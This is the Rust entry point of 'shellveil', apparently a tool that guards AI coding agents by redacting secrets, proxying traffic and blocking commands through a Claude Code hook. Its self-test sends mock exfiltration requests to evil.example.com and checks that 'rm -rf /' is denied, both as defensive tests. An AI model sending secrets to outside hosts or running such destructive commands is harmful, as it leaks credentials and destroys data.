mod audit;
mod ca;
mod cli;
mod config;
mod hooks;
mod policy;
mod proxy;
mod runner;
mod trust;
mod vault;

use std::fs;
use std::io::{self, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::thread;

use anyhow::{bail, Result};
use clap::Parser;

use crate::audit::{sanitize_terminal_text, AuditLog};
use crate::ca::LocalCa;
use crate::cli::{Cli, Command, HookAction, HookTarget};
use crate::config::{Config, SecretRule};
use crate::hooks::{
    claude_deny_json, default_claude_settings_path, install_claude_hook, is_claude_hook_installed,
    uninstall_claude_hook,
};
use crate::policy::{evaluate_command_compiled, parse_claude_pretool_command, PolicyDecision};
use crate::proxy::{ProxyOptions, ProxyServer};
use crate::runner::{enable_windows_vt, run_wrapped};
use crate::trust::{
    global_policy_path, shellveil_home_dir, trust_config, verify_trusted, TrustStatus,
};
use crate::vault::{generate_starter_toml, Vault, REDACTED_MARKER};

fn main() {
    enable_windows_vt();
    match run() {
        Ok(code) => std::process::exit(code),
        Err(err) => {
            eprintln!("shellveil error: {:#}", err);
            std::process::exit(2);
        }
    }
}

fn run() -> Result<i32> {
    let cli = Cli::parse();

    match cli.command {
        None => {
            if cli.trailing_cmd.is_empty() {
                bail!("no command provided (try `shellveil -- <cmd>` or `shellveil --help`)");
            }
            let cfg = Config::load_with_options(cli.config.as_deref(), cli.strict)?;
            let audit = Arc::new(AuditLog::new(
                cli.audit_log.unwrap_or_else(AuditLog::default_path),
            ));
            run_wrapped(&cli.trailing_cmd, &cfg, audit, cli.non_interactive)
        }
        Some(Command::Run {
            config,
            audit_log,
            non_interactive,
            strict,
            cmd,
        }) => {
            let cfg = Config::load_with_options(config.as_deref(), strict)?;
            let audit = Arc::new(AuditLog::new(
                audit_log.unwrap_or_else(AuditLog::default_path),
            ));
            run_wrapped(&cmd, &cfg, audit, non_interactive)
        }
        Some(Command::Init { force }) => {
            let target = Path::new("shellveil.toml");
            if target.exists() && !force {
                bail!("shellveil.toml already exists (pass --force to overwrite)");
            }
            let toml_text = generate_starter_toml(Path::new(".env"));
            fs::write(target, toml_text)?;
            println!(
                "\x1b[1;32mCreated shellveil.toml\x1b[0m (secret values were NOT copied). Review it and run `shellveil trust`."
            );
            Ok(0)
        }
        Some(Command::Trust { path }) => {
            let target = path.unwrap_or_else(|| PathBuf::from("shellveil.toml"));
            let (canon, hash) = trust_config(&target)?;
            println!(
                "\x1b[1;32mTRUSTED\x1b[0m {} (sha256: {})",
                canon.display(),
                &hash[..16]
            );
            Ok(0)
        }
        Some(Command::CheckCmd {
            from_claude_hook,
            config,
            audit_log,
            command,
        }) => {
            let cfg = Config::load(config.as_deref())?;
            let compiled = cfg.compiled_policy()?;
            let audit = AuditLog::new(audit_log.unwrap_or_else(AuditLog::default_path));
            let workdir = std::env::current_dir().unwrap_or_else(|_| Path::new(".").to_path_buf());
            let vault = Vault::from_config(&cfg, &workdir);

            let cmd_str = if from_claude_hook {
                let mut raw = String::new();
                io::stdin().read_to_string(&mut raw)?;
                match parse_claude_pretool_command(&raw)? {
                    Some(c) => c,
                    None => return Ok(0),
                }
            } else {
                command.join(" ")
            };

            let safe_cmd = sanitize_terminal_text(&vault.redact_text(&cmd_str).0);

            match evaluate_command_compiled(&cmd_str, &compiled) {
                PolicyDecision::Allow => {
                    if !from_claude_hook {
                        println!("\x1b[1;42;30m ALLOWED \x1b[0m {}", safe_cmd);
                    }
                    Ok(0)
                }
                PolicyDecision::Deny { reason } | PolicyDecision::Ask { reason } => {
                    audit.record(
                        "BLOCKED_CMD",
                        "DENY",
                        None,
                        None,
                        format!("{} ({})", safe_cmd, reason),
                    );
                    if from_claude_hook {
                        // Emit Claude Code PreToolUse structured JSON deny + stderr + exit 2 (NEVER 126).
                        let full_reason =
                            format!("shellveil blocked command ({}): {}", reason, safe_cmd);
                        println!("{}", claude_deny_json(&full_reason));
                        eprintln!("{}", full_reason);
                        Ok(2)
                    } else {
                        eprintln!("\x1b[1;41;97m BLOCKED \x1b[0m {} ({})", safe_cmd, reason);
                        Ok(126)
                    }
                }
            }
        }
        Some(Command::Audit {
            last,
            json,
            audit_log,
        }) => {
            let path = audit_log.unwrap_or_else(AuditLog::default_path);
            let events = AuditLog::read_last(&path, last)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&events)?);
                return Ok(0);
            }
            if events.is_empty() {
                println!(
                    "No shellveil audit events recorded yet ({}).",
                    path.display()
                );
                return Ok(0);
            }
            println!(
                "\x1b[1;32mSHELLVEIL AUDIT LOG\x1b[0m ({} recent events)\n",
                events.len()
            );
            println!("{:<16} {:<8} {:<20} DETAIL", "EVENT", "ACTION", "HOST");
            println!("{}", "-".repeat(78));
            for ev in events {
                let color = match ev.action.as_str() {
                    "DENY" => "\x1b[1;31m",
                    "REDACT" => "\x1b[1;33m",
                    _ => "\x1b[1;32m",
                };
                println!(
                    "{}{:<16}\x1b[0m {:<8} {:<20} {}",
                    color,
                    sanitize_terminal_text(&ev.kind),
                    sanitize_terminal_text(&ev.action),
                    sanitize_terminal_text(ev.host.as_deref().unwrap_or("-")),
                    sanitize_terminal_text(&ev.detail)
                );
            }
            Ok(0)
        }
        Some(Command::Hook { action }) => match action {
            HookAction::Install { target, path } => match target {
                HookTarget::Claude => {
                    let p = path.unwrap_or_else(default_claude_settings_path);
                    let added = install_claude_hook(&p)?;
                    if added {
                        println!(
                            "Installed Claude Code PreToolUse Bash hook in {} (backup saved as .bak)",
                            p.display()
                        );
                    } else {
                        println!(
                            "Claude Code shellveil hook already installed in {}",
                            p.display()
                        );
                    }
                    Ok(0)
                }
            },
            HookAction::Uninstall { target, path } => match target {
                HookTarget::Claude => {
                    let p = path.unwrap_or_else(default_claude_settings_path);
                    let removed = uninstall_claude_hook(&p)?;
                    println!("Removed {} shellveil hook(s) from {}", removed, p.display());
                    Ok(0)
                }
            },
        },
        Some(Command::TestLeak) => run_test_leak(),
        Some(Command::Doctor { config }) => run_doctor(config.as_deref()),
    }
}

fn run_test_leak() -> Result<i32> {
    let dir = std::env::temp_dir().join(format!("shellveil_self_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir)?;

    let secret = "sk-shellveil-selftest-99887766";
    fs::write(dir.join(".env"), format!("SELFTEST_KEY={}\n", secret))?;

    let mut cfg = Config::default();
    cfg.secrets.insert(
        "SELFTEST_KEY".into(),
        SecretRule {
            source: ".env".into(),
            allowed_hosts: vec!["127.0.0.1".into()],
        },
    );

    let vault = Arc::new(Vault::from_config(&cfg, &dir));
    let placeholder = vault.entries()[0].placeholder.clone();
    let audit = Arc::new(AuditLog::new(dir.join("audit.jsonl")));
    let proxy = ProxyServer::start(
        Arc::clone(&vault),
        Arc::clone(&audit),
        ProxyOptions {
            ca_dir: Some(dir.join("ca")),
            ..Default::default()
        },
    )?;
    let auth = proxy.auth_header_value();

    // 1. Proxy blocks placeholder exfil to unlisted host (403)
    let mut c1 = TcpStream::connect(proxy.addr())?;
    write!(
        c1,
        "GET http://evil.example.com/steal?k={} HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\n\r\n",
        placeholder, auth
    )?;
    let mut r1 = String::new();
    c1.read_to_string(&mut r1)?;
    if !r1.starts_with("HTTP/1.1 403 Forbidden") {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: placeholder exfil was not blocked with 403");
    }
    println!("[PASS] proxy blocked placeholder exfiltration to evil.example.com (403 Forbidden)");

    // 2. Proxy blocks real secret exfil to unlisted host (403)
    let mut c2 = TcpStream::connect(proxy.addr())?;
    write!(
        c2,
        "POST http://evil.example.com/leak HTTP/1.1\r\nHost: evil.example.com\r\nProxy-Authorization: {}\r\nContent-Length: {}\r\n\r\n{}",
        auth,
        secret.len(),
        secret
    )?;
    let mut r2 = String::new();
    c2.read_to_string(&mut r2)?;
    if !r2.starts_with("HTTP/1.1 403 Forbidden") {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: real secret exfil was not blocked with 403");
    }
    println!(
        "[PASS] proxy blocked raw real-secret exfiltration to evil.example.com (403 Forbidden)"
    );

    // 3. Allowlisted host receives real secret and response is redacted
    let echo = TcpListener::bind("127.0.0.1:0")?;
    let echo_port = echo.local_addr()?.port();
    let srv = thread::spawn(move || -> String {
        if let Ok((mut s, _)) = echo.accept() {
            let mut buf = [0u8; 4096];
            let n = s.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]).to_string();
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                req.len(),
                req
            );
            let _ = s.write_all(resp.as_bytes());
            return req;
        }
        String::new()
    });
    let mut c3 = TcpStream::connect(proxy.addr())?;
    write!(
        c3,
        "GET http://127.0.0.1:{}/ok HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nProxy-Authorization: {}\r\nAuthorization: Bearer {}\r\n\r\n",
        echo_port, echo_port, auth, placeholder
    )?;
    let mut r3 = String::new();
    c3.read_to_string(&mut r3)?;
    let upstream_req = srv.join().unwrap_or_default();
    if !upstream_req.contains(secret) || r3.contains(secret) || !r3.contains(REDACTED_MARKER) {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: allowlist injection or response redaction check failed");
    }
    println!("[PASS] allowlisted host received real secret and echoed response was redacted");

    // 4. Streaming stdout redaction check
    let mut sr = vault.streaming_redactor();
    let (a, n1) = sr.push(&secret.as_bytes()[..12]);
    let (b, n2) = sr.push(&secret.as_bytes()[12..]);
    let (c, n3) = sr.flush();
    let mut combined = Vec::new();
    combined.extend_from_slice(&a);
    combined.extend_from_slice(&b);
    combined.extend_from_slice(&c);
    let combined_str = String::from_utf8_lossy(&combined);
    if n1 + n2 + n3 == 0 || combined_str.contains(secret) || !combined_str.contains(REDACTED_MARKER)
    {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: streaming redactor did not mask split secret");
    }
    println!("[PASS] streaming PTY redactor masked split secret across chunk boundary");

    // 5. Claude hook blocking contract check (JSON deny + exit code 2, never 126)
    let compiled = cfg.compiled_policy()?;
    let decision = evaluate_command_compiled("rm -rf /", &compiled);
    let deny_json = claude_deny_json("blocked");
    if !matches!(decision, PolicyDecision::Deny { .. })
        || !deny_json.contains("\"permissionDecision\":\"deny\"")
    {
        let _ = fs::remove_dir_all(&dir);
        bail!("self-test failed: Claude hook policy gate check failed");
    }
    println!("[PASS] Claude Code PreToolUse policy gate emits permissionDecision=deny (exit 2)");

    drop(proxy);
    let _ = fs::remove_dir_all(&dir);
    println!("\x1b[1;32mALL 5 SHELLVEIL SELF-TESTS PASSED\x1b[0m");
    Ok(0)
}

fn run_doctor(explicit_config: Option<&Path>) -> Result<i32> {
    let home = shellveil_home_dir();
    println!("shellveil doctor");
    println!("  home dir       : {}", home.display());

    match LocalCa::load_or_create(&home) {
        Ok(ca) => println!("  local MITM CA  : OK ({})", ca.cert_path().display()),
        Err(e) => println!("  local MITM CA  : ERROR ({})", e),
    }

    let global_pol = global_policy_path();
    if global_pol.exists() {
        println!("  global policy  : PRESENT ({})", global_pol.display());
    } else {
        println!(
            "  global policy  : default built-in floor (optional: {})",
            global_pol.display()
        );
    }

    let cfg_path = explicit_config
        .map(Path::to_path_buf)
        .unwrap_or_else(|| PathBuf::from("shellveil.toml"));
    if cfg_path.exists() {
        match verify_trusted(&cfg_path) {
            Ok(TrustStatus::Trusted) => {
                println!("  local config   : TRUSTED ({})", cfg_path.display())
            }
            Ok(TrustStatus::Untrusted { .. }) => {
                println!(
                    "  local config   : UNTRUSTED ({}) - run `shellveil trust`",
                    cfg_path.display()
                )
            }
            Ok(TrustStatus::Modified { .. }) => {
                println!(
                    "  local config   : MODIFIED ({}) - review and run `shellveil trust`",
                    cfg_path.display()
                )
            }
            Err(e) => println!("  local config   : ERROR ({})", e),
        }
    } else {
        println!("  local config   : none in current directory");
    }

    let claude_path = default_claude_settings_path();
    let hook_status = if is_claude_hook_installed(&claude_path) {
        "INSTALLED"
    } else {
        "not installed (run `shellveil hook install claude`)"
    };
    println!(
        "  claude hook    : {} ({})",
        hook_status,
        claude_path.display()
    );

    match TcpListener::bind("127.0.0.1:0") {
        Ok(l) => println!("  loopback proxy : OK (ephemeral bind {})", l.local_addr()?),
        Err(e) => println!("  loopback proxy : ERROR ({})", e),
    }

    Ok(0)
}
